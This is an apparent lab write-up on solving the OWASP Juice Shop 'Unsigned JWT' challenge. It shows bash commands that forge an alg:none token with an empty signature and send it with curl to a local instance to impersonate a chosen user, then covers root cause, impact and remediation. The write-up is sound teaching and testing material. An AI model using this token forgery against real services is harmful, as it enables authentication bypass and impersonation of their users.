# A08 — Software and Data Integrity Failures

> The API trusts a JWT with `alg:none` and no signature — so we mint our own token claiming to be anyone.

| | |
|---|---|
| **OWASP Top 10:2025** | A08 — Software and Data Integrity Failures |
| **Juice Shop challenge(s)** | Unsigned JWT (⭐⭐⭐⭐⭐⭐) |
| **Vulnerability class** | JWT `alg:none` signature-stripping (unverified token integrity) |
| **Tool used** | `base64` + `curl` (`python3` optional) |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
A JWT is `base64url(header).base64url(payload).signature`. The signature is what makes the token *tamper-proof*: change a claim and the signature no longer matches. The `alg:none` attack abuses verifiers that accept a token whose header says "no algorithm" and therefore skip signature checking entirely — letting an attacker forge arbitrary claims. That's a data-integrity failure: the server trusts data it never verified.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)); `base64` (built in).
- The **Unsigned JWT** challenge specifically wants a token whose payload email is `jwtn3d@juice-sh.op`.

> `jwt_tool` is broken on this box's Python 3.14, so we forge the token by hand with `base64`.

## 3. Reconnaissance — how you find it
1. Log in and grab your JWT (it's returned in `authentication.token` and set as a cookie). Decode the three parts — the header reads `{"alg":"RS256","typ":"JWT"}` and the payload holds `data.email`, `role`, etc.
2. The attack idea: rewrite the header to `{"alg":"none"}`, set any claims we like in the payload, and **drop the signature** (leave the third segment empty). If the server accepts it, it isn't verifying signatures.

## 4. Exploitation — step by step

### Step 1 — Forge the header (`alg:none`)
Base64url-encode (map `+/`→`-_`, strip `=` padding):
```bash
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
echo "$H"
# eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
```

### Step 2 — Forge the payload with the target identity
```bash
P=$(printf '{"data":{"email":"jwtn3d@juice-sh.op"},"iat":1}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
echo "$P"
# eyJkYXRhIjp7ImVtYWlsIjoiand0bjNkQGp1aWNlLXNoLm9wIn0sImlhdCI6MX0
```

### Step 3 — Assemble the token with an EMPTY signature
For `alg:none` the third segment is blank, so the token **ends in a dot**:
```bash
TOKEN="$H.$P."
echo "$TOKEN"
# verify the header really decodes to alg:none:
printf '%s' "$H" | base64 -d; echo
```
Output:
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJkYXRhIjp7ImVtYWlsIjoiand0bjNkQGp1aWNlLXNoLm9wIn0sImlhdCI6MX0.
{"alg":"none","typ":"JWT"}
```
The header decodes to `{"alg":"none","typ":"JWT"}` and there is no signature after the final dot.

### Step 4 — Present the forged token
Send it as both the `Authorization` header and the `token` cookie (Juice Shop checks both):
```bash
curl -s http://localhost:3000/rest/user/whoami \
  -H "Authorization: Bearer $TOKEN" --cookie "token=$TOKEN"
```
The server accepts the unsigned token and processes our chosen identity. The challenge's detector watches for a valid-but-unsigned token carrying `jwtn3d@juice-sh.op`.

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"]=="Unsigned JWT"])'
# -> ['Unsigned JWT']
```

## Screenshot
![A08 — forged alg:none JWT](../screenshots/a08-cli.png)

## 6. Root cause
The token verifier honors the algorithm named in the attacker-controlled **header** and treats `none` as "no signature required," so it never checks integrity. The client effectively decides whether its own token is trusted.

## 7. Impact
Full authentication/authorization bypass: an attacker forges a token for any user (or elevates `role` to `admin`) without any key. Every `alg:none`-accepting endpoint is impersonatable.

## 8. Remediation
- **Reject `alg:none`** and pin the expected algorithm server-side (don't let the header choose it).
- Verify every token's signature against a strong secret/key (long HS256 secret, or RS256 with proper key management); also guard against RS256→HS256 key-confusion.
- Validate `exp`/`iat`/issuer/audience; rotate keys.

## References
- OWASP Top 10: A08 Software and Data Integrity Failures
- CWE-347: Improper Verification of Cryptographic Signature; RFC 8725 (JWT BCP)
